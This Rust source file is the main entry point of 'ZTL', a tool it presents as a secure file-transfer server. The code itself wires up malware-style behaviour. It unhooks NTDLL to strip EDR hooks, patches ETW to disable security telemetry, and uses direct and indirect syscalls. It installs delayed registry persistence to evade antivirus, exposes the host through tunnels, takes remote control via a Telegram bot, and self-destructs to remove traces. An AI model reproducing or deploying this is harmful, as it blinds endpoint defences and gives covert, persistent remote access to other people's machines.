//! # ZTL (Zero Time Link) - The Heart of the Operation
//! 
//! Welcome to ZTL, where secure file transfers meet stealth technology. This is where everything
//! comes together - think of this as the conductor of our digital orchestra.
//! 
//! ## What Makes ZTL Special?
//! 
//! ZTL isn't just another file server. It's a sophisticated piece of software designed for situations
//! where you need to move files quickly, securely, and without leaving traces. Whether you're a
//! security researcher, pentester, or just someone who values privacy, ZTL has your back.
//! 
//! ## The Magic Under the Hood
//! 
//! * **Smart Web Server**: Built on Actix-web, it's fast and handles multiple users like a pro
//! * **Automatic Tunneling**: Uses ngrok to punch through firewalls and NAT - no port forwarding hassles
//! * **Stealth Mode**: Flies under the radar with advanced evasion techniques
//! * **Self-Destruct**: Like something out of a spy movie - automatically cleans up after itself
//! * **Dynamic Everything**: Ports, delays, behaviors - nothing is predictable
//! * **Telegram Integration**: Get updates on your phone, control remotely
//! 
//! ## How It All Works Together
//! 
//! Think of ZTL as a Swiss Army knife for file operations:
//! 1. **Authentication**: Keeps the bad guys out with solid login protection
//! 2. **File Server**: Handles your uploads/downloads with a beautiful web interface
//! 3. **Tunneling**: Makes your local server accessible from anywhere on the internet
//! 4. **Stealth Operations**: Keeps everything running smoothly without attracting attention
//! 5. **Monitoring**: Watches network connectivity and heals itself if things go wrong
//! 
//! ## Security Philosophy
//! 
//! We believe in defense in depth. Every layer matters:
//! * Encrypted everything (files, configs, communications)
//! * Stealth operations that adapt to their environment
//! * Time-based self-destruction (because permanent is rarely good in security)
//! * Dynamic resource management (behaves like normal software)

// Module declarations - organized by functionality
mod core;
mod security;
mod stealth;
mod persistence;
mod network;
mod file_operations;
mod emergency;
mod integrations;
mod testing;
mod utils;
mod native;  // Native C/C++ FFI for advanced stealth

use actix_web::{
    App, HttpServer, middleware,
    web::{self},
    HttpResponse, cookie::{Cookie, SameSite},
};
use log::{info, warn, error};
use std::sync::Arc;
use tokio::sync::Mutex;
use tokio::time::{sleep, Duration};
use serde::Deserialize;
use askama::Template;
use crate::security::authentication::{AuthState, LoginTemplate};
use crate::core::config::Config;
use crate::file_operations::file_server::FileServer;
use crate::stealth::evasion_controller::{initialize_global_evasion, execute_with_global_evasion};
use crate::stealth::behavioral_camouflage::initialize_behavioral_camouflage;
#[cfg(target_os = "windows")]
use crate::persistence::stealth_autostart::initialize_stealth_persistence;
use crate::network::port_manager::PortManager;
use crate::network::tunnel_manager::TunnelManager;
use crate::emergency::shutdown::{EmergencyControls, generate_auth_token, emergency_kill_handler, is_shutdown_triggered};
use std::sync::atomic::{AtomicBool, Ordering};

// Global flag to signal shutdown
static SHUTDOWN_SIGNAL: AtomicBool = AtomicBool::new(false);

/// Simple login form structure
/// 
/// Nothing fancy here - just captures what users type into the login form.
/// We keep it simple because sometimes simple is more secure.
#[derive(Deserialize)]
struct LoginForm {
    username: String,
    password: String,
}

/// Shows the login page to users
/// 
/// This is the front door to ZTL. We render a clean, simple login form that doesn't
/// scream "I'm a security tool!" - it just looks like any other login page you'd find
/// on the internet.
async fn login_page() -> HttpResponse {
    let template = LoginTemplate { error: None };
    match template.render() {
        Ok(body) => HttpResponse::Ok()
            .content_type("text/html; charset=utf-8")
            .body(body),
        Err(_) => HttpResponse::InternalServerError().finish(),
    }
}

/// Handles login attempts
/// 
/// When someone submits the login form, this is where the magic happens. We check their
/// credentials against our user database and either let them in or politely tell them
/// to try again. On success, we set a secure session cookie and redirect them to the
/// main file interface.
async fn login_handler(
    form: web::Form<LoginForm>,
    auth_state: web::Data<AuthState>,
) -> HttpResponse {
    let is_valid = auth_state.validate_user(&form.username, &form.password).await;
    
    if is_valid {
        // Create secure session cookie
        let mut cookie = Cookie::new("ztl_session", "authenticated");
        cookie.set_path("/");
        cookie.set_http_only(true);
        cookie.set_same_site(SameSite::Strict);
        
        HttpResponse::Found()
            .cookie(cookie)
            .append_header(("Location", "/"))
            .finish()
    } else {
        // Show error message on login page
        let template = LoginTemplate {
            error: Some("Invalid username or password".to_string()),
        };
        match template.render() {
            Ok(body) => HttpResponse::Ok()
                .content_type("text/html; charset=utf-8")
                .body(body),
            Err(_) => HttpResponse::InternalServerError().finish(),
        }
    }
}

/// Starts a self-destruct timer that will trigger shutdown after the specified duration
async fn start_self_destruct_timer(duration: Duration) {
    sleep(duration).await;
    info!("⏰ Self-destruct timer expired, triggering shutdown...");
    SHUTDOWN_SIGNAL.store(true, Ordering::SeqCst);
}

#[tokio::main]
async fn main() -> std::io::Result<()> {
    // Initialize logger
    env_logger::init_from_env(env_logger::Env::new().default_filter_or("info"));
    
    // Initialize behavioral camouflage first (appears most legitimate)
    let _camouflage = initialize_behavioral_camouflage().await;
    
    // Initialize master evasion controller with all techniques
    let _evasion_controller = initialize_global_evasion().await;
    
    // ═══════════════════════════════════════════════════════════════════
    // ADVANCED STEALTH INITIALIZATION (Windows only)
    // ═══════════════════════════════════════════════════════════════════
    #[cfg(target_os = "windows")]
    {
        use crate::stealth::etw_patcher;
        use crate::stealth::indirect_syscall;
        use crate::stealth::EtwPatchStatus;
        
        // 0. FIRST: Unhook NTDLL using C++ native code (removes ALL EDR hooks)
        info!("🛡️ Initializing advanced stealth features...");
        info!("   → Unhooking NTDLL (C++ native)...");
        if crate::native::init() {
            info!("   ✓ NTDLL unhooking: SUCCESS - EDR hooks removed");
        } else {
            warn!("   ⚠ NTDLL unhooking: Failed (continuing with hooked ntdll)");
        }
        
        // 1. Patch ETW (disable EDR telemetry) - Now works on clean ntdll!
        match etw_patcher::patch_etw() {
            Ok(EtwPatchStatus::Patched) => {
                info!("   ✓ ETW patching: SUCCESS - EDR telemetry disabled");
            }
            Ok(EtwPatchStatus::AlreadyPatched) => {
                info!("   ✓ ETW patching: Already patched");
            }
            Ok(status) => {
                info!("   ✓ ETW patching: {:?}", status);
            }
            Err(e) => {
                warn!("   ⚠ ETW patching failed: {}", e);
            }
        }
        
        // 2. Try DIRECT SYSCALLS first (C++ ASM - completely bypasses ntdll)
        let direct_count = crate::native::direct_syscall::init();
        let use_direct = direct_count > 0;
        
        if use_direct {
            info!("   ✓ Direct syscalls (ASM): {} syscalls resolved - PRIMARY", direct_count);
            // Log SSNs for verification
            if let Some(ssn) = crate::native::direct_syscall::get_syscall_number("NtAllocateVirtualMemory") {
                info!("     - NtAllocateVirtualMemory SSN: 0x{:X}", ssn);
            }
            if let Some(ssn) = crate::native::direct_syscall::get_syscall_number("NtProtectVirtualMemory") {
                info!("     - NtProtectVirtualMemory SSN: 0x{:X}", ssn);
            }
        } else {
            warn!("   ⚠ Direct syscalls (ASM): Failed, falling back to indirect...");
        }
        
        // 3. Initialize Rust INDIRECT SYSCALLS as fallback (or backup)
        if indirect_syscall::init() {
            if use_direct {
                info!("   ✓ Indirect syscalls (Rust): Initialized - BACKUP");
            } else {
                info!("   ✓ Indirect syscalls (Rust): Initialized - PRIMARY (fallback)");
            }
            // Log SSN info for verification
            if let Some(manager) = indirect_syscall::get_manager() {
                if !use_direct {
                    if let Some(info) = manager.get_syscall("NtAllocateVirtualMemory") {
                        info!("     - NtAllocateVirtualMemory SSN: 0x{:X}", info.ssn);
                    }
                }
                let hook_count = manager.get_hook_count();
                if hook_count > 0 {
                    warn!("     ⚠ {} EDR hooks detected in ntdll", hook_count);
                }
            }
        } else {
            if use_direct {
                warn!("   ⚠ Indirect syscalls (Rust): Failed (not critical, using direct)");
            } else {
                warn!("   ⚠ BOTH syscall methods failed! Stealth may be compromised.");
            }
        }
        
        info!("🛡️ Advanced stealth features initialized");
    }


    
    #[cfg(not(target_os = "windows"))]
    {
        info!("🛡️ Advanced stealth features: Windows-only (skipped on this platform)");
    }
    
    // Initialize STEALTH persistence with delayed installation (AV-safe)
    // Windows-only: Uses registry-based persistence
    #[cfg(target_os = "windows")]
    {
        // CRITICAL: Checks if persistence is installed first
        // - If NOT installed: Uses shorter delay (1-3 min) to ensure installation before restart
        // - If already installed: Uses longer delay (10-30 min) for re-installation
        info!("Initializing stealth persistence system (delayed installation for AV evasion)...");
        
        // Check persistence status first
        use crate::persistence::stealth_autostart::check_stealth_persistence_status;
        let status = check_stealth_persistence_status();
        info!("Persistence status: {}", status);
        
        // Only add initial delay if persistence is already installed (to avoid detection on re-install)
        if status.contains("✅") {
            // Already installed - add delay before checking/scheduling
            use std::time::{SystemTime, UNIX_EPOCH};
            let seed = SystemTime::now().duration_since(UNIX_EPOCH)
                .unwrap_or_default()
                .as_secs();
            let initial_delay = (seed % 180) + 30; // 30 seconds to 3.5 minutes
            info!("Persistence already installed, waiting {} seconds before verification...", initial_delay);
            sleep(Duration::from_secs(initial_delay)).await;
        } else {
            // NOT installed - minimal delay (10-30 seconds) before scheduling
            use std::time::{SystemTime, UNIX_EPOCH};
            let seed = SystemTime::now().duration_since(UNIX_EPOCH)
                .unwrap_or_default()
                .as_secs();
            let initial_delay = (seed % 20) + 10; // 10-30 seconds
            info!("Persistence not installed, waiting {} seconds before scheduling installation...", initial_delay);
            sleep(Duration::from_secs(initial_delay)).await;
        }
        
        // Use stealth persistence which has adaptive delay based on installation status
        if let Err(e) = initialize_stealth_persistence().await {
            error!("Stealth persistence initialization failed: {}", e);
            warn!("Persistence will not be installed automatically");
        } else {
            info!("✓ Stealth persistence scheduled (adaptive delay based on installation status)");
        }
    }
    
    // Unix/macOS: Use launchd/systemd persistence
    #[cfg(any(target_os = "linux", target_os = "macos"))]
    {
        info!("📦 Unix/macOS persistence: Using launchd/systemd (if enabled)");
        // Unix persistence is handled separately via --install-autostart flag
    }
    
    // Create config and auth state
    let mut config = Config::new();
    let auth_state = web::Data::new(AuthState::new());
    
    // Create dynamic port manager
    let port_manager = Arc::new(PortManager::with_preferred_port(config.port));
    let actual_port = port_manager.find_available_port().await
        .expect("Failed to find an available port");
    config.port = actual_port;
    
    info!("✓ Allocated dynamic port: {}", actual_port);
    
    // Create emergency controls with random auth token
    let auth_token = generate_auth_token();
    info!("🔑 Emergency kill switch token: {}", auth_token);
    info!("   Use header: X-Auth-Token: {}", auth_token);
    let emergency_controls = Arc::new(EmergencyControls::new(auth_token));
    let emergency_controls_data = web::Data::new(emergency_controls.clone());
    
    let config = Arc::new(config);
    let file_server = Arc::new(Mutex::new(FileServer::new()));
    
    // Setup server
    let server_address = format!("0.0.0.0:{}", actual_port);
    info!("Service on {}", server_address);
    
    let config_clone = config.clone();
    let file_server_clone = file_server.clone();
    let auth_state_clone = auth_state.clone();

    // Start self-destruct timer (1 hour)
    tokio::spawn(start_self_destruct_timer(Duration::from_secs(3600)));
    
    let server = HttpServer::new(move || {
        App::new()
            .app_data(web::Data::new(config_clone.clone()))
            .app_data(web::Data::new(file_server_clone.clone()))
            .app_data(auth_state_clone.clone())
            .app_data(emergency_controls_data.clone())
            .wrap(middleware::Logger::default())
            .wrap(middleware::DefaultHeaders::new().add(("X-Frame-Options", "DENY")))
            .service(
                web::resource("/login")
                    .route(web::get().to(login_page))
                    .route(web::post().to(login_handler))
            )
            .service(
                web::resource("/emergency/kill")
                    .route(web::post().to(emergency_kill_handler))
            )
            .service(file_operations::file_server::index)
            .service(file_operations::file_server::download_folder)
            .service(file_operations::file_server::preview)
            .service(file_operations::file_server::upload_files)
            .service(file_operations::file_server::download_file)
    })
    .bind(&server_address)?
    .run();
    
    // Setup resilient tunneling and connectivity monitor
    let config_clone = config.clone();
    let _port_manager_clone = port_manager.clone();
    
    tokio::spawn(async move {
        execute_with_global_evasion(|| {
            tokio::spawn(async move {
                // Use multi-provider tunnel manager for failover
                let tunnel_manager = TunnelManager::new();
                
                match tunnel_manager.create_tunnel_resilient(config_clone.port).await {
                    Ok(public_url) => {
                        info!("✓ Tunnel established: {}", public_url);
                        info!("   Provider: {}", tunnel_manager.get_current_provider().await);
                    }
                    Err(e) => {
                        error!("✗ All tunnel providers failed: {}", e);
                        error!("   Server running on local port only: {}", config_clone.port);
                    }
                }
                
                // Start connectivity monitoring
                let mut monitor = network::connectivity_monitor::ConnectivityMonitor::new(config_clone.port);
                monitor.start_monitoring().await;
            })
        }).await;
    });
    
    // Monitor port health and restart if killed
    let port_manager_clone2 = port_manager.clone();
    tokio::spawn(async move {
        port_manager_clone2.monitor_port_health(|killed_port| {
            warn!("⚠️  Port {} was killed! Application will need manual restart with new port.", killed_port);
            // Note: Full auto-restart would require server handle, simplified for now
        }).await;
    });

    // Start Telegram bot in the background
    tokio::spawn(async {
        if let Err(e) = integrations::telegram_bot::run_bot().await {
            error!("Telegram bot error: {}", e);
        }
    });

    // Monitor for shutdown signal (self-destruct OR emergency kill)
    let server_handle = server.handle();
    tokio::spawn(async move {
        while !SHUTDOWN_SIGNAL.load(Ordering::SeqCst) && !is_shutdown_triggered() {
            sleep(Duration::from_secs(1)).await;
        }
        
        if is_shutdown_triggered() {
            info!("🚨 Emergency shutdown detected");
        } else {
            info!("⏰ Self-destruct timer expired");
        }
        
        info!("Stopping server...");
        server_handle.stop(true).await;
    });
    
    // Wait for server to complete
    server.await
}